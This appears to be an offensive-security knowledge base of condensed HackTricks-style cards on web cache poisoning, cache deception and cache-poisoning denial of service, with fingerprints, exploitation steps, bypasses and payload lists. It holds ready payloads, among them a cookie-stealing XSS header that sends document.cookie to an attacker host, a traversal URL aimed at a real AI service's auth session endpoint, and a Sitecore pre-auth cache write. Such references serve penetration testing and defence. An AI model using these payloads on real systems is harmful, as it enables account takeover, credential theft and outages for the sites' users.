- Path-traversal cache poisoning: /share/%2F..%2Fapi/auth/session?cachebuster=123 caches sensitive endpoint (ChatGPT ATO)
- Cookie-reflection: Cookie value reflected unsanitized -> XSS cached for bucket (Discourse type-cast color_scheme_id)
- Header-reflection XSS + CDN/WAF .js seeding race (parallel .js + / request) -> poisoned HTML variant
- Sitecore pre-auth HtmlCache write via XAML AddToCache reflective call
- Cache deception: profile.php/x.css returns HTML with secrets, cached under .css key, attacker fetches it
- CSPT+extension caching: traversal redirects authenticated fetch to /v1/token.css, CDN caches victim token JSON under public key


## Escalation
- Cross-user stored XSS -> zero-click ATO by mass-exfiltrating document.cookie when cookies not HttpOnly
- Cache deception of authenticated HTML -> harvest JWT/CSRF/session material -> targeted ATO
- Path-traversal poisoning -> steal auth token / OpenAI API key from /api/auth/session
- CSPT WCD -> public retrieval of victim token JSON = full ATO
- Sitecore HtmlCache poisoning -> chain post-auth deserialization RCE
- PURGE verb exposed -> on-demand re-poison / flush healthy entry


## Bypasses
- Cache key uses Host only while origin templates X-Forwarded-Host -> single response poisons all
- CDN normalizes Host casing for key but forwards raw casing to origin
- CDN does not decode/normalize %2F..%2F but origin does
- siz%65 URL-encoded duplicate param omitted by cache but used by backend (Fastly/Varnish)
- Illegal header field (\) forwarded and cached as 400 when Cache-Control absent (Akamai)
- ATS CVE-2021-27577: fragment forwarded to backend but excluded from cache key (/#/../?r=javascript:alert(1))
- Cloudflare previously cached 403 (S3/Azure bad-Authorization) responses
- Extension-based caching treats .css/.js suffix as static, ignores sensitive Vary headers
- gzip response skips Rack::ETag private marking -> shared cacheable key-bearing response
- SameSite=Lax: use top-level navigation (meta refresh/link) not subresource to send victim cookie


## Payloads
```
GET / \n Host: target \n X-Forwarded-Host: evil.com
GET /assets/main.js \n X-Forwarded-Host: attacker.com
curl -H 'Content-Type: invalid-value' https://github.com/user/repo ; curl -X PURGE https://github.com/user/repo
GET /static/app.js \n X-HTTP-Method-Override: HEAD
GET /static/logo.png \n X-Forwarded-Scheme: http
X-Forwarded-Host: a."?><script>alert(1)</script>
Host: TaRgEt.CoM (casing mismatch)
https://chat.openai.com/share/%2F..%2Fapi/auth/session?cachebuster=123
Cookie: fehost=asd"%2balert(1)%2b" ; color_scheme_id=2"><b data-cache-probe=1>
GET /contact/report-abuse?report=albinowax (body: report=innocent-victim) [fat GET]
User-Agent: Mo00ozilla/5.0</script><script>new Image().src='https://attacker.oastify.com?a='+document.cookie</script>
POST /-/xaml/Sitecore.Shell.Xaml.WebControl __PARAMETERS=AddToCache("key","<html>payload</html>")&__SOURCE=...&__ISEVENT=1
profile.php/nonexistent.js , profile.php/%2e%2e/test.js
?userId=../../../v1/token.css -> https://api.example.com/v1/token.css
GET /?cacheBuster=1 with victim session cookie
<meta http-equiv=refresh content="0; url=https://target.com/?cacheBuster=1"> (SameSite=Lax top-level nav to seed authed cache)
```


## Tools
- Param Miner (Burp)
- Web Cache Vulnerability Scanner (wcvs -u example.com)
- toxicache (Go scanner)
- CacheDecepHound (Python)
- Burp Repeater 'Send group in parallel' single-packet; Burp Proxy Match & Replace
- iustin24 new-headers gist


## Notes
- Poisoning = malicious content served to others; Deception = victim's sensitive content stored and retrieved by attacker
- Cache deception needs proxy caching by extension not content-type (profile.php/x.css has text/html mime but cached)
- Vary header can turn unkeyed header into keyed (must know victim's User-Agent to target)
- A bare Cache-Control: no-cache is NOT equivalent to private; verify at CDN
- RubyGems issue fixed Jul 2026, model not current exploit; Sitecore chain detailed in sitecore README


## Related
- pentesting-web/cache-deception/cache-poisoning-to-dos.md
- pentesting-web/cache-deception/cache-poisoning-via-url-discrepancies.md
- pentesting-web/http-request-smuggling/index.html
- pentesting-web/special-http-headers.md
- pentesting-web/content-security-policy-csp-bypass/ (trusted-loader selector hijacking)
- network-services-pentesting/pentesting-web/sitecore/README.md



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Multi-hit cache-commit persistence loops (Shopify case): some multi-layer caches require several identical hits before committing a poisoned object, and a single shared cache can span many localized hosts for cross-domain blast radius. Card mentions the parallel .js race but not the 'reseed N times in a loop then verify' primitive. Add a one-liner: repeat identical poison GETs until HIT, then crawl sibling hosts sharing the namespace.
- HTTP Request Smuggling -> cache poisoning/deception: raw explicitly points to using request smuggling to poison/deceive caches. Card only lists http-request-smuggling under Related with no note that smuggling is itself a cache-poison/deception delivery vector. Add to Exploitation/Escalation.

**Accuracy / corrections:**
- Card's 'Easiest' payload line labels X-Forwarded-For reflection but uses an X-Forwarded-Host script payload; raw has the same mild mismatch, so not card-introduced, but the card perpetuates conflating XFF-reflection with the XFH payload.

---

<!-- card:cache-poisoning-to-dos.md -->
### ▸ Cache Poisoning to DoS (CPDoS)
*source: `methodology/cards/vuln/cache-poisoning-to-dos.md`*

# Cache Poisoning to DoS (CPDoS)

`pentesting-web/cache-deception/cache-poisoning-to-dos.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/cache-deception/cache-poisoning-to-dos.md)

> Make the origin return an error, blank body, or broken redirect for a request the cache still treats as cacheable, so the stored poisoned object denies service to every user sharing that cache key.

## Fire when you see (fingerprints)
- Shared-cache headers in responses: X-Cache, CF-Cache-Status, Cache-Status, Age
- A cacheable asset (e.g. /app.js, static paths) fronted by a CDN
- Origin that errors on oversized/meta-char headers or unexpected Content-Type while CDN forwards them
- Method-override middleware honoring X-HTTP-Method-Override / X-HTTP-Method / X-Method-Override
- Unkeyed headers (Host port, X-Forwarded-Host/Port, Forwarded) reflected into response/redirect
- Next.js / framework internal caches (ISR)


## Detection
- Lowest-blast-radius flow: baseline request -> poison request -> validation request without malicious input; compare status, body length, X-Cache/CF-Cache-Status/Cache-Status/Age
- Use a sacrificial endpoint or unkeyed cache-buster first
- For frameworks, compare the same endpoint with and without framework-specific cache/data headers, watch Cache-Control, body length, shared-cache headers


## Exploitation
- HTTP Header Oversize (HHO): header block accepted by cache but rejected by origin (effective when CDN limit > origin limit)
- HTTP Meta Character (HMC): control chars \0 \b \r \n or malformed/bogus Content-Type forwarded by cache, refused by origin
- Unkeyed header triggering origin error (e.g. X-Amz-Website-Location-Redirect) where cache key doesn't vary on it
- HTTP Method Override (HMO): X-HTTP-Method-Override: HEAD turns GET into HEAD at origin -> 200 OK Content-Length:0 blanks asset; also TRACE/PUT/DELETE/POST
- Unkeyed Port: Host: target:1 reflected into redirect Location to unused port
- Long Redirect DoS: unkeyed param copied into redirect that resolves to 414/431 on follow-up
- Host header case normalization: mixed-case Host poisons canonical bucket when cache normalizes but origin uses raw value
- Path normalization / static-rule confusion: static-looking key (/assets, .css/.js, encoded dots %2e) maps to dynamic origin route returning error
- Fat GET: GET with a body where origin rejects or reads body params but cache keys only URL
- Framework/internal cache: coerce 204 No Content, 200 with Content-Length:0, or private/no-store -> s-maxage/stale-while-revalidate


## Escalation
- A single poisoned cache entry denies the resource to all users on that cache key
- Blank an HTML page or JS asset without a traditional error page via framework cache bugs


## Bypasses
- Exploit discrepancy where CDN/header limit is larger than origin/framework limit
- Encoded dot-segments (%2e) and static extensions to desync cache classification from origin routing


## Payloads
```
X-Oversized-Header: Big-Value-0000...0000
X-Metachar-Header: \0
Content-Type: HelloWorld
X-Amz-Website-Location-Redirect: someThing
X-HTTP-Method-Override: HEAD
Host: redacted.com:1
GET /login?x=veryLongUrl (redirect -> 414 URI Too Large)
Host: Cdn.redacted.com (mixed case)
GET /api/v1%2e1/user
Fat GET: GET /index.html with Content-Length: 3 and body xyz
```


## Tools
- curl


## Notes
- Next.js DoS via cache poisoning: GHSA-67rr-84xm-4c7r
- Confirm with status + body length + cache-header deltas, not status alone


## Related
- cache-poisoning-via-url-discrepancies.md
- network-services-pentesting/pentesting-web/nextjs.md

---

<!-- card:cache-poisoning-via-url-discrepancies.md -->
### ▸ Cache poisoning via cache/origin URL discrepancies
*source: `methodology/cards/vuln/cache-poisoning-via-url-discrepancies.md`*

# Cache poisoning via cache/origin URL discrepancies

`pentesting-web/cache-deception/cache-poisoning-via-url-discrepancies.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/cache-deception/cache-poisoning-via-url-discrepancies.md)

> Discrepancies in how a cache proxy and origin parse delimiters, encodings and dot-segments let an attacker get a dynamic/personalized/malicious response stored under a reusable cacheable key.

## Fire when you see (fingerprints)
- CDN in front of origin (Cloudflare, CloudFront, Nginx, Node, Spring, Rails, OpenLiteSpeed)
- Cache keys that preserve a suffix/static-extension/normalized path the origin discards
- Static-extension or static-directory cache rules (/static,/assets,/wp-content,/media,/templates,/public,/shared)
- Special-cased static files (/robots.txt,/favicon.ico,/index.html)
- Framework delimiter behaviors: Spring matrix-var ';', Rails format '.', OpenLiteSpeed null-byte, Nginx newline


## Detection
- Step1: find non-cacheable requests to monitor URL handling
- Step2: append random suffix to path, compare response to detect a delimiter char
- Step3: insert candidate delimiter before random suffix; changed response indicates delimiter use
- Encoding probe: load path unencoded, then URL-encode different chars and check if encoded path served the cached response (inconsistency)
- Dot-segment probe: compare cache-busted baseline vs normalized and non-normalized variants
- Use only non-sensitive test accounts — a successful cache-deception probe may publish a response


## Exploitation
- Delimiter + static extension: cache keys /home$image.png while origin treats $image.png as suffix and routes to /home
- Static dir + encoded traversal: cache keys /home/..%2fstatic/something as /static/something while origin returns /home
- Static file special-case: /home/..%2Frobots.txt keyed as /robots.txt but origin responds /home
- Encoding mismatch: origin decodes /myAccount%3Fparam -> /myAccount?param but cache keeps /myAccount%3Fparam


## Escalation
- Store personalized response under reusable key (info disclosure)
- Store XSS/redirect response, or reference to attacker-controlled JavaScript, under a static key


## Bypasses
- Abuse Cloudflare default cacheable-extension list (7z,css,js,png,pdf,svg,woff,... full list in page) to force caching of dynamic responses
- 'Cacheable by extension' != always cached — storage still depends on method, code, cache-control, size, plan, rules


## Payloads
```
/hello;var=a/world;var1=b;var2=c (Spring matrix var -> /hello/world)
/MyAccount.css (Rails format select -> /MyAccount)
/MyAccount%00aaa (OpenLiteSpeed null-byte truncation)
/users/MyAccount%0aaaa (Nginx newline separator)
/home$image.png
/static/..%2Fhome , /static/..%5Chome
/home/..%2Frobots.txt
/myAccount%3Fparam
```


## Tools
- Burp (cache-buster + variant comparison)


## Notes
- Based on PortSwigger 'Gotta cache em all' (Kettle)
- Goal: cache classifies request as cacheable while origin routes same URL to dynamic endpoint


## Related
- pentesting-web/cache-deception
- pentesting-web/cache-deception/README (Web Cache Deception)

---

